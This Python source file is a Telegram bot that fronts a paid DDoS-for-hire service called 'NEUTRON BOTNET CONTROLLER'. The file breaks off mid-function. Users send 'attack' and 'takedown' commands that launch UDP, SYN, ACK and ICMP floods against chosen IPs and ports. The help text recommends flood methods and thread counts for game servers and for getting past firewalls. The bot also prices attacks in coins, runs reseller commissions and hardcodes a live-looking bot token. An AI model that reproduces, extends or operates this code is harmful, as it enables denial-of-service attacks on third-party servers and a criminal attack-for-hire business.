# telegram_bot.py
"""
Complete Telegram Bot with all commands as buttons (no slash commands)
Author: NEUTRONNNN_KILLER
"""

import asyncio
import aiohttp
import json
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CallbackQueryHandler, MessageHandler, filters, ContextTypes
from datetime import datetime
import requests

# Configuration
BOT_TOKEN = "7658507873:AAGCp2lTN8BDg97XunTR9WpbQtSK1STgsuE"
API_BASE_URL = "http://localhost:8000/api"
ADMIN_IDS = [8016491077]  # Add your Telegram IDs

# Store user sessions
user_sessions = {}

class TelegramBot:
    def __init__(self):
        self.application = None
        
    async def start(self):
        """Start the bot"""
        self.application = Application.builder().token(BOT_TOKEN).build()
        
        # Add handlers
        self.application.add_handler(CallbackQueryHandler(self.handle_callback))
        self.application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, self.handle_message))
        
        # Start polling
        await self.application.initialize()
        await self.application.start()
        await self.application.updater.start_polling()
        
        print("🤖 Telegram Bot Started!")
        
    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle text messages"""
        user_id = update.effective_user.id
        text = update.message.text
        
        # Check for command-like messages
        if text.lower().startswith("attack "):
            await self.handle_attack_command(update, text)
        elif text.lower().startswith("takedown "):
            await self.handle_takedown_command(update, text)
        elif text.lower().startswith("stop "):
            await self.handle_stop_command(update, text)
        else:
            # Show main menu on any other message
            await self.show_main_menu(update, context)
    
    async def handle_attack_command(self, update: Update, text: str):
        """Handle manual attack command: attack IP PORT DURATION THREADS API_KEY"""
        parts = text.split()
        if len(parts) < 6:
            await update.message.reply_text("❌ Usage: attack IP PORT DURATION THREADS API_KEY\nExample: attack 1.2.3.4 27015 45 12 YOUR_KEY")
            return
        
        _, ip, port, duration, threads, api_key = parts[:6]
        
        try:
            response = requests.post(
                f"{API_BASE_URL}/attack",
                json={
                    "target_ip": ip,
                    "target_port": int(port),
                    "duration": int(duration),
                    "threads": int(threads),
                    "method": 0,
                    "api_key": api_key
                }
            )
            
            if response.status_code == 200:
                data = response.json()
                await update.message.reply_text(
                    f"✅ ATTACK STARTED!\n\n"
                    f"🎯 Target: {ip}:{port}\n"
                    f"⏱️ Duration: {duration} seconds\n"
                    f"🧵 Threads: {threads}\n"
                    f"📊 Est. PPS: {int(threads)*125000:,}\n"
                    f"🆔 Attack ID: {data['attack_id']}\n\n"
                    f"Use: stop {data['attack_id']} to stop"
                )
            else:
                await update.message.reply_text(f"❌ Attack failed: {response.text}")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {e}")
    
    async def handle_takedown_command(self, update: Update, text: str):
        """Handle takedown command: takedown IP PORT DURATION API_KEY"""
        parts = text.split()
        if len(parts) < 5:
            await update.message.reply_text("❌ Usage: takedown IP PORT DURATION API_KEY\nExample: takedown 1.2.3.4 27015 45 YOUR_KEY")
            return
        
        _, ip, port, duration, api_key = parts[:5]
        
        try:
            response = requests.post(
                f"{API_BASE_URL}/takedown",
                json={
                    "target_ip": ip,
                    "target_port": int(port),
                    "duration": int(duration),
                    "api_key": api_key
                }
            )
            
            if response.status_code == 200:
                data = response.json()
                await update.message.reply_text(
                    f"🔥 TAKEDOWN STARTED!\n\n"
                    f"🎯 Target: {ip}:{port}\n"
                    f"⚡ Bandwidth: {data['bandwidth_gbps']} Gbps\n"
                    f"📦 PPS: {data['pps']:,}\n"
                    f"⏱️ Duration: {duration} seconds\n"
                    f"🆔 Attack ID: {data['attack_id']}\n\n"
                    f"💰 Cost: {data['cost']} coins\n"
                    f"💎 Balance: {data['balance_remaining']} coins"
                )
            else:
                await update.message.reply_text(f"❌ Takedown failed: {response.text}")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {e}")
    
    async def handle_stop_command(self, update: Update, text: str):
        """Handle stop command: stop ATTACK_ID"""
        parts = text.split()
        if len(parts) < 2:
            await update.message.reply_text("❌ Usage: stop ATTACK_ID")
            return
        
        _, attack_id = parts[:2]
        
        try:
            response = requests.get(f"{API_BASE_URL}/stop/{attack_id}")
            if response.status_code == 200:
                await update.message.reply_text(f"✅ Attack {attack_id} stopped successfully!")
            else:
                await update.message.reply_text(f"❌ Failed to stop attack: {response.text}")
        except Exception as e:
            await update.message.reply_text(f"❌ Error: {e}")
    
    async def show_main_menu(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Show main menu with all commands as buttons"""
        keyboard = [
            [
                InlineKeyboardButton("🔑 API Keys", callback_data="menu_keys"),
                InlineKeyboardButton("⚔️ Attack", callback_data="menu_attack")
            ],
            [
                InlineKeyboardButton("📊 Stats", callback_data="menu_stats"),
                InlineKeyboardButton("🌐 Sources", callback_data="menu_sources")
            ],
            [
                InlineKeyboardButton("👤 Profile", callback_data="menu_profile"),
                InlineKeyboardButton("💰 Balance", callback_data="menu_balance")
            ],
            [
                InlineKeyboardButton("📜 History", callback_data="menu_history"),
                InlineKeyboardButton("🔒 Security", callback_data="menu_security")
            ],
            [
                InlineKeyboardButton("ℹ️ Help", callback_data="menu_help"),
                InlineKeyboardButton("🔄 Refresh", callback_data="menu_refresh")
            ]
        ]
        
        # Add admin buttons if user is admin
        if update.effective_user.id in ADMIN_IDS:
            keyboard.append([
                InlineKeyboardButton("👑 Admin Panel", callback_data="menu_admin"),
                InlineKeyboardButton("📈 Reseller", callback_data="menu_reseller")
            ])
        
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch real stats
        try:
            response = requests.get(f"{API_BASE_URL}/stats")
            if response.status_code == 200:
                stats = response.json()
                active_attacks = stats.get('active_attacks', 0)
                version = stats.get('version', '3.0.0')
            else:
                active_attacks = 0
                version = "3.0.0"
        except:
            active_attacks = 0
            version = "3.0.0"
        
        text = (
            "🔥 *NEUTRON BOTNET CONTROLLER* 🔥\n\n"
            f"⚡ *Active Attacks:* {active_attacks}\n"
            f"🔧 *Attack Engine:* C Binary (1M+ PPS)\n"
            f"🎯 *Game Server Mode:* READY\n"
            f"📡 *Status:* ONLINE\n\n"
            f"👇 *Select an option:*"
        )
        
        if update.callback_query:
            await update.callback_query.edit_message_text(
                text,
                reply_markup=reply_markup,
                parse_mode="Markdown"
            )
        else:
            await update.message.reply_text(
                text,
                reply_markup=reply_markup,
                parse_mode="Markdown"
            )
    
    async def handle_callback(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle button callbacks"""
        query = update.callback_query
        await query.answer()
        
        data = query.data
        
        # Menu navigation
        if data == "menu_keys":
            await self.show_keys_menu(query)
        elif data == "menu_attack":
            await self.show_attack_menu(query)
        elif data == "menu_stats":
            await self.show_stats(query)
        elif data == "menu_sources":
            await self.show_sources(query)
        elif data == "menu_profile":
            await self.show_profile(query)
        elif data == "menu_balance":
            await self.show_balance(query)
        elif data == "menu_history":
            await self.show_history(query)
        elif data == "menu_security":
            await self.show_security_menu(query)
        elif data == "menu_admin":
            await self.show_admin_menu(query)
        elif data == "menu_reseller":
            await self.show_reseller_menu(query)
        elif data == "menu_help":
            await self.show_help(query)
        elif data == "menu_refresh":
            await self.show_main_menu(update, context)
        
        # Key management callbacks
        elif data == "gen_key":
            await self.generate_key(query)
        elif data == "my_keys":
            await self.list_keys(query)
        elif data == "revoke_key":
            await self.revoke_key_prompt(query)
        elif data == "renew_key":
            await self.renew_key_prompt(query)
        elif data == "key_stats":
            await self.key_stats_prompt(query)
        elif data == "transfer_key":
            await self.transfer_key_prompt(query)
        
        # Attack callbacks
        elif data == "start_attack":
            await self.start_attack_prompt(query)
        elif data == "stop_attack":
            await self.stop_attack_prompt(query)
        elif data == "attack_methods":
            await self.show_attack_methods(query)
        elif data == "test_attack":
            await self.test_attack_prompt(query)
        elif data == "active_attacks":
            await self.show_active_attacks(query)
        elif data == "attack_logs":
            await self.show_attack_logs(query)
        
        # Source management
        elif data == "add_source":
            await self.add_source_prompt(query)
        elif data == "remove_source":
            await self.remove_source_prompt(query)
        elif data == "source_stats":
            await self.source_stats(query)
        elif data == "admin_users":
            await self.admin_list_users(query)
        elif data == "admin_broadcast":
            await self.admin_broadcast_prompt(query)
        elif data == "admin_stats":
            await self.admin_show_stats(query)
        elif data == "admin_logs":
            await self.admin_show_logs(query)
        elif data == "admin_backup":
            await self.admin_backup(query)
        elif data == "admin_config":
            await self.admin_config(query)
        elif data == "emergency_stop":
            await self.emergency_stop(query)
        elif data == "reload_config":
            await self.reload_config(query)
        elif data == "confirm_emergency_stop":
            await self.confirm_emergency_stop(query)
        
        # Admin actions
        elif data == "admin_users":
            await self.admin_list_users(query)
        elif data == "admin_broadcast":
            await self.admin_broadcast_prompt(query)
        elif data == "admin_stats":
            await self.admin_show_stats(query)
        elif data == "admin_logs":
            await self.admin_show_logs(query)
        elif data == "admin_backup":
            await self.admin_backup(query)
        elif data == "admin_config":
            await self.admin_config(query)
        elif data == "emergency_stop":
            await self.emergency_stop(query)
        elif data == "reload_config":
            await self.reload_config(query)
        elif data == "confirm_emergency_stop":
            await self.confirm_emergency_stop(query)
        
        # Security callbacks
        elif data == "rotate_key":
            await self.rotate_key_prompt(query)
        elif data == "ip_whitelist":
            await self.show_ip_whitelist(query)
        elif data == "add_ip":
            await self.add_ip_prompt(query)
        elif data == "remove_ip":
            await self.remove_ip_prompt(query)
        
        # Reseller callbacks
        elif data == "reseller_stats":
            await self.reseller_stats(query)
        elif data == "reseller_keys":
            await self.reseller_keys(query)
        elif data == "reseller_commission":
            await self.reseller_commission(query)
        elif data == "reseller_downline":
            await self.reseller_downline(query)
        
        # Back button
        elif data == "back_main":
            await self.show_main_menu(update, context)
    
    async def show_keys_menu(self, query):
        """Show API key management menu"""
        keyboard = [
            [
                InlineKeyboardButton("➕ Generate Key", callback_data="gen_key"),
                InlineKeyboardButton("📋 My Keys", callback_data="my_keys")
            ],
            [
                InlineKeyboardButton("❌ Revoke Key", callback_data="revoke_key"),
                InlineKeyboardButton("🔄 Renew Key", callback_data="renew_key")
            ],
            [
                InlineKeyboardButton("📊 Key Stats", callback_data="key_stats"),
                InlineKeyboardButton("🔁 Transfer Key", callback_data="transfer_key")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔑 *API KEY MANAGEMENT*\n\n"
            "Manage your API keys for botnet access.\n\n"
            "• *Generate Key* - Create new API key (100 coins)\n"
            "• *My Keys* - List all your keys\n"
            "• *Revoke Key* - Delete existing key\n"
            "• *Renew Key* - Extend expiry date\n"
            "• *Key Stats* - View usage statistics\n"
            "• *Transfer Key* - Send key to another user",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_attack_menu(self, query):
        """Show attack menu"""
        keyboard = [
            [
                InlineKeyboardButton("💥 Start Attack", callback_data="start_attack"),
                InlineKeyboardButton("🛑 Stop Attack", callback_data="stop_attack")
            ],
            [
                InlineKeyboardButton("🎯 Takedown Mode", callback_data="test_attack"),
                InlineKeyboardButton("📋 Attack Methods", callback_data="attack_methods")
            ],
            [
                InlineKeyboardButton("📊 Active Attacks", callback_data="active_attacks"),
                InlineKeyboardButton("📜 Attack Logs", callback_data="attack_logs")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "⚔️ *ATTACK CONTROL PANEL*\n\n"
            "Launch and manage DDoS attacks.\n\n"
            "• *Start Attack* - Custom parameters\n"
            "• *Stop Attack* - Stop by attack ID\n"
            "• *Takedown Mode* - Auto-optimized (5 Gbps, 1.5M PPS)\n"
            "• *Attack Methods* - Available L4 methods\n"
            "• *Active Attacks* - View running attacks\n"
            "• *Attack Logs* - Past attack history\n\n"
            "💡 *Quick Commands:*\n"
            "`attack IP PORT DURATION THREADS API_KEY`\n"
            "`takedown IP PORT DURATION API_KEY`\n"
            "`stop ATTACK_ID`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_stats(self, query):
        """Show botnet statistics"""
        keyboard = [
            [InlineKeyboardButton("🔄 Refresh", callback_data="menu_stats")],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch stats from API
        try:
            response = requests.get(f"{API_BASE_URL}/stats")
            if response.status_code == 200:
                stats = response.json()
                stats_text = (
                    "📊 *BOTNET STATISTICS*\n\n"
                    f"⚡ *Active Attacks:* {stats.get('active_attacks', 0)}\n"
                    f"🔧 *Version:* {stats.get('version', '3.0.0')}\n"
                    f"✅ *Binary Ready:* {stats.get('binary_ready', 'Unknown')}\n\n"
                    f"🕐 *Last Updated:* {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
                )
            else:
                stats_text = "❌ Failed to fetch statistics"
        except:
            stats_text = "❌ API connection failed"
        
        await query.edit_message_text(
            stats_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_sources(self, query):
        """Show attack sources"""
        keyboard = [
            [
                InlineKeyboardButton("➕ Add Source", callback_data="add_source"),
                InlineKeyboardButton("❌ Remove Source", callback_data="remove_source")
            ],
            [
                InlineKeyboardButton("📊 Source Stats", callback_data="source_stats"),
                InlineKeyboardButton("🔄 Refresh", callback_data="menu_sources")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch sources from API
        try:
            response = requests.get(f"{API_BASE_URL}/sources")
            if response.status_code == 200:
                sources = response.json().get("sources", [])
                if sources:
                    sources_text = "🌐 *ATTACK SOURCES*\n\n"
                    for s in sources:
                        status_emoji = "🟢" if s.get('status') == 'online' else "🔴"
                        sources_text += (
                            f"{status_emoji} *{s.get('ip', 'Unknown')}*\n"
                            f"   Bandwidth: {s.get('bandwidth_gbps', 0)} Gbps\n"
                            f"   Load: {s.get('current_load', 0)}%\n"
                            f"   Location: {s.get('location', 'Unknown')}\n\n"
                        )
                else:
                    sources_text = "📭 No sources configured"
            else:
                sources_text = "❌ Failed to fetch sources"
        except:
            sources_text = "❌ API connection failed"
        
        await query.edit_message_text(
            sources_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_profile(self, query):
        """Show user profile"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch actual user data from API (would need auth token)
        profile_text = (
            "👤 *USER PROFILE*\n\n"
            "📛 *Username:* Use /login first\n"
            "🆔 *User ID:* Login to see\n"
            "👑 *Role:* User\n"
            "🔑 *API Keys:* Generate from Key Management\n\n"
            "💡 *Tip:* Use /login to authenticate"
        )
        
        await query.edit_message_text(
            profile_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_balance(self, query):
        """Show user balance"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch balance from API
        try:
            response = requests.get(f"{API_BASE_URL}/user/balance")
            if response.status_code == 200:
                balance = response.json()
                balance_text = (
                    "💰 *BALANCE INFORMATION*\n\n"
                    f"💎 *Coins:* {balance.get('balance', 0)}\n"
                    f"🪙 *Currency:* {balance.get('currency', 'coins')}\n\n"
                    "💡 *Attack Cost:* 10 coins per Gbps/second\n"
                    "🎁 *Generate Key:* 100 coins\n"
                    "📈 *Reseller Commission:* 20%\n\n"
                    "📊 *Estimated cost for takedown:* ~450 coins (45 sec, 5 Gbps)"
                )
            else:
                balance_text = "❌ Failed to fetch balance\n\nUse /login first to authenticate"
        except:
            balance_text = "❌ API connection failed"
        
        await query.edit_message_text(
            balance_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_history(self, query):
        """Show attack history"""
        keyboard = [
            [InlineKeyboardButton("🔄 Refresh", callback_data="menu_history")],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch history from API
        try:
            response = requests.get(f"{API_BASE_URL}/user/history?limit=10")
            if response.status_code == 200:
                history = response.json().get("attacks", [])
                if history:
                    history_text = "📜 *ATTACK HISTORY*\n\n"
                    for h in history[:10]:
                        status_emoji = "✅" if h.get('status') == 'completed' else "🔄" if h.get('status') == 'running' else "❌"
                        history_text += (
                            f"{status_emoji} *{h.get('target', 'Unknown')}*\n"
                            f"   Method: {h.get('method', 'UDP')} | Duration: {h.get('duration', 0)}s\n"
                            f"   Bandwidth: {h.get('bandwidth_gbps', 0)} Gbps\n"
                            f"   Status: {h.get('status', 'Unknown')}\n"
                            f"   {h.get('started_at', '')[:10]}\n\n"
                        )
                else:
                    history_text = "📭 No attack history\n\nStart an attack first!"
            else:
                history_text = "❌ Failed to fetch history\n\nUse /login first"
        except:
            history_text = "❌ API connection failed"
        
        await query.edit_message_text(
            history_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_security_menu(self, query):
        """Show security settings menu"""
        keyboard = [
            [
                InlineKeyboardButton("🔄 Rotate API Key", callback_data="rotate_key"),
                InlineKeyboardButton("📋 IP Whitelist", callback_data="ip_whitelist")
            ],
            [
                InlineKeyboardButton("➕ Add IP", callback_data="add_ip"),
                InlineKeyboardButton("❌ Remove IP", callback_data="remove_ip")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔒 *SECURITY SETTINGS*\n\n"
            "Manage your API security.\n\n"
            "• *Rotate API Key* - Generate new key, revoke old\n"
            "• *IP Whitelist* - View whitelisted IPs\n"
            "• *Add IP* - Add IP to whitelist\n"
            "• *Remove IP* - Remove IP from whitelist\n\n"
            "⚠️ *Warning:* IP whitelisting restricts API access",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_admin_menu(self, query):
        """Show admin panel menu"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
            [
                InlineKeyboardButton("👥 List Users", callback_data="admin_users"),
                InlineKeyboardButton("📢 Broadcast", callback_data="admin_broadcast")
            ],
            [
                InlineKeyboardButton("📊 Admin Stats", callback_data="admin_stats"),
                InlineKeyboardButton("📜 System Logs", callback_data="admin_logs")
            ],
            [
                InlineKeyboardButton("💾 Backup", callback_data="admin_backup"),
                InlineKeyboardButton("⚙️ Config", callback_data="admin_config")
            ],
            [
                InlineKeyboardButton("🛑 EMERGENCY STOP", callback_data="emergency_stop"),
                InlineKeyboardButton("🔄 Reload Config", callback_data="reload_config")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "👑 *ADMIN CONTROL PANEL*\n\n"
            "System administration tools.\n\n"
            "• *List Users* - View all registered users\n"
            "• *Broadcast* - Send message to all users\n"
            "• *Admin Stats* - System wide statistics\n"
            "• *System Logs* - View error logs\n"
            "• *Backup* - Database backup\n"
            "• *Config* - System configuration\n"
            "• *Emergency Stop* - STOP ALL ATTACKS\n\n"
            "⚠️ *Warning:* These actions affect all users!",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_reseller_menu(self, query):
        """Show reseller panel menu"""
        keyboard = [
            [
                InlineKeyboardButton("📊 Reseller Stats", callback_data="reseller_stats"),
                InlineKeyboardButton("🔑 Reseller Keys", callback_data="reseller_keys")
            ],
            [
                InlineKeyboardButton("💰 Commission Report", callback_data="reseller_commission"),
                InlineKeyboardButton("👥 Downline Users", callback_data="reseller_downline")
            ],
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📈 *RESELLER PANEL*\n\n"
            "Manage your reseller business.\n\n"
            "• *Reseller Stats* - View your performance\n"
            "• *Reseller Keys* - Keys from downline\n"
            "• *Commission Report* - Earnings breakdown\n"
            "• *Downline Users* - Your referred users\n\n"
            "💰 *Commission Rate:* 20% on all sales",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_help(self, query):
        """Show help information"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="back_main")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        help_text = (
            "ℹ️ *NEUTRON BOTNET HELP*\n\n"
            "📌 *Getting Started*\n"
            "1. Generate an API key from Key Management\n"
            "2. Use the key to start attacks\n"
            "3. Monitor stats and history\n\n"
            
            "📌 *Attack Methods*\n"
            "• UDP - Best for game servers (high bandwidth)\n"
            "• SYN - Half-open connections\n"
            "• ACK - Firewall bypass\n"
            "• ICMP - Ping flood\n"
            "• ALL - Combined methods\n\n"
            
            "📌 *Threads to PPS Mapping*\n"
            "• 8 threads = ~1,000,000 PPS\n"
            "• 12 threads = ~1,500,000 PPS (Recommended)\n"
            "• 16 threads = ~2,000,000 PPS\n\n"
            
            "📌 *Pricing*\n"
            "• Attack cost: 10 coins/Gbps/second\n"
            "• API key: 100 coins\n"
            "• Reseller commission: 20%\n\n"
            
            "📌 *Quick Commands*\n"
            "`attack IP PORT DURATION THREADS API_KEY`\n"
            "`takedown IP PORT DURATION API_KEY`\n"
            "`stop ATTACK_ID`\n\n"
            
            "📌 *Support*\n"
            "Contact: @NEUTRON_SUPPORT"
        )
        
        await query.edit_message_text(
            help_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def generate_key(self, query):
        """Generate new API key"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Call API to generate key
        try:
            response = requests.post(
                f"{API_BASE_URL}/generate_key",
                json={"max_concurrent": 5, "expiry_days": 30}
            )
            if response.status_code == 200:
                data = response.json()
                key_text = (
                    "✅ *API KEY GENERATED*\n\n"
                    f"🔑 *Key:* `{data['api_key']}`\n"
                    f"⚡ *Max Concurrent:* {data['max_concurrent']}\n"
                    f"📅 *Expiry:* {data['expiry']}\n"
                    f"💰 *Balance Remaining:* {data['balance_remaining']} coins\n\n"
                    "⚠️ *Save this key! It won't be shown again.*"
                )
            else:
                key_text = "❌ Failed to generate key\n\nUse /login first"
        except Exception as e:
            key_text = f"❌ Error: {e}"
        
        await query.edit_message_text(
            key_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def list_keys(self, query):
        """List user's API keys"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        # Fetch keys from API
        try:
            response = requests.get(f"{API_BASE_URL}/keys/list")
            if response.status_code == 200:
                keys = response.json().get("keys", [])
                if keys:
                    keys_text = "🔑 *YOUR API KEYS*\n\n"
                    for k in keys:
                        status_emoji = "🟢" if k.get('status') == 'active' else "🔴"
                        keys_text += (
                            f"{status_emoji} *{k.get('key_value', 'Unknown')}*\n"
                            f"   Max Concurrent: {k.get('max_concurrent', 1)}\n"
                            f"   Attacks: {k.get('total_attacks', 0)}\n"
                            f"   Last Used: {k.get('last_used') or 'Never'}\n\n"
                        )
                else:
                    keys_text = "📭 No API keys found.\nUse 'Generate Key' to create one."
            else:
                keys_text = "❌ Failed to fetch keys\n\nUse /login first"
        except:
            keys_text = "❌ API connection failed"
        
        await query.edit_message_text(
            keys_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def revoke_key_prompt(self, query):
        """Prompt for key to revoke"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "❌ *REVOKE API KEY*\n\n"
            "Send the API key you want to revoke as a message.\n\n"
            "Format: `revoke YOUR_API_KEY_HERE`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def renew_key_prompt(self, query):
        """Prompt for key to renew"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔄 *RENEW API KEY*\n\n"
            "Send the API key you want to renew.\n\n"
            "Format: `renew YOUR_API_KEY_HERE`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def key_stats_prompt(self, query):
        """Prompt for key stats"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📊 *KEY STATISTICS*\n\n"
            "Send the API key to see stats.\n\n"
            "Format: `keystats YOUR_API_KEY_HERE`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def transfer_key_prompt(self, query):
        """Prompt for key transfer"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_keys")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🔁 *TRANSFER API KEY*\n\n"
            "Send details in format:\n\n"
            "`transfer KEY_VALUE TO_USERNAME`",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def start_attack_prompt(self, query):
        """Prompt for attack parameters"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "⚔️ *START NEW ATTACK*\n\n"
            "Send attack parameters in this format:\n\n"
            "`attack TARGET_IP PORT DURATION THREADS API_KEY`\n\n"
            "*Example:*\n"
            "`attack 192.168.1.1 27015 45 12 YOUR_API_KEY`\n\n"
            "*Threads Guide:*\n"
            "• 8 threads = 1,000,000 PPS\n"
            "• 12 threads = 1,500,000 PPS (Recommended)\n"
            "• 16 threads = 2,000,000 PPS\n\n"
            "*Methods:* UDP (default), SYN, ACK, ICMP, ALL",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def stop_attack_prompt(self, query):
        """Prompt for attack ID to stop"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🛑 *STOP ATTACK*\n\n"
            "Send the attack ID you want to stop.\n\n"
            "Format: `stop ATTACK_ID_HERE`\n\n"
            "To see active attacks, use 'Active Attacks' button.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_attack_methods(self, query):
        """Show available attack methods"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        methods_text = (
            "🎯 *AVAILABLE ATTACK METHODS*\n\n"
            "• *UDP (0)* - User Datagram Protocol flood\n"
            "  Best for game servers, high bandwidth\n\n"
            "• *SYN (1)* - SYN flood (half-open)\n"
            "  Effective against stateful firewalls\n\n"
            "• *ACK (2)* - ACK flood\n"
            "  Bypasses some protection systems\n\n"
            "• *ICMP (3)* - Ping flood\n"
            "  Basic but effective\n\n"
            "• *ALL (4)* - All methods combined\n"
            "  Hardest to block, recommended for tough targets\n\n"
            "💡 *Recommendation:* Use UDP (0) for game servers"
        )
        
        await query.edit_message_text(
            methods_text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def test_attack_prompt(self, query):
        """Prompt for test attack"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "🎯 *TEST ATTACK (5 seconds)*\n\n"
            "Send test attack parameters:\n\n"
            "`test TARGET_IP PORT API_KEY`\n\n"
            "*Example:*\n"
            "`test 192.168.1.1 27015 YOUR_API_KEY`\n\n"
            "⚠️ This is a 5-second test attack only.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_active_attacks(self, query):
        """Show active attacks"""
        keyboard = [
            [InlineKeyboardButton("🔄 Refresh", callback_data="active_attacks")],
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        try:
            response = requests.get(f"{API_BASE_URL}/active")
            if response.status_code == 200:
                attacks = response.json().get("active_attacks", {})
                if attacks:
                    text = "📊 *ACTIVE ATTACKS*\n\n"
                    for attack_id, info in attacks.items():
                        text += (
                            f"🆔 *ID:* `{attack_id}`\n"
                            f"🎯 *Target:* {info.get('target', 'Unknown')}\n"
                            f"⏱️ *Remaining:* {info.get('remaining', 'N/A')}\n"
                            f"🧵 *Threads:* {info.get('threads', 'N/A')}\n"
                            f"💀 *Method:* {info.get('method', 'UDP')}\n"
                            f"📊 *PPS:* ~{info.get('threads', 12) * 125000:,}\n"
                            f"⏰ *Elapsed:* {info.get('elapsed_seconds', 0)}s\n\n"
                        )
                    text += "\nUse `stop ATTACK_ID` to stop an attack"
                else:
                    text = "📭 No active attacks running"
            else:
                text = "❌ Failed to fetch active attacks"
        except:
            text = "❌ API connection failed"
        
        await query.edit_message_text(
            text,
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def show_attack_logs(self, query):
        """Show attack logs"""
        keyboard = [
            [InlineKeyboardButton("🔙 Back", callback_data="menu_attack")]
        ]
        reply_markup = InlineKeyboardMarkup(keyboard)
        
        await query.edit_message_text(
            "📜 *ATTACK LOGS*\n\n"
            "Use the 'History' button in main menu to see your attack history.",
            reply_markup=reply_markup,
            parse_mode="Markdown"
        )
    
    async def add_source_prompt(self, query):
        """Prompt for adding new source"""
        if query.from_user.id not in ADMIN_IDS:
            await query.edit_message_text("❌ Admin access required")
            return
        
        keyboard = [
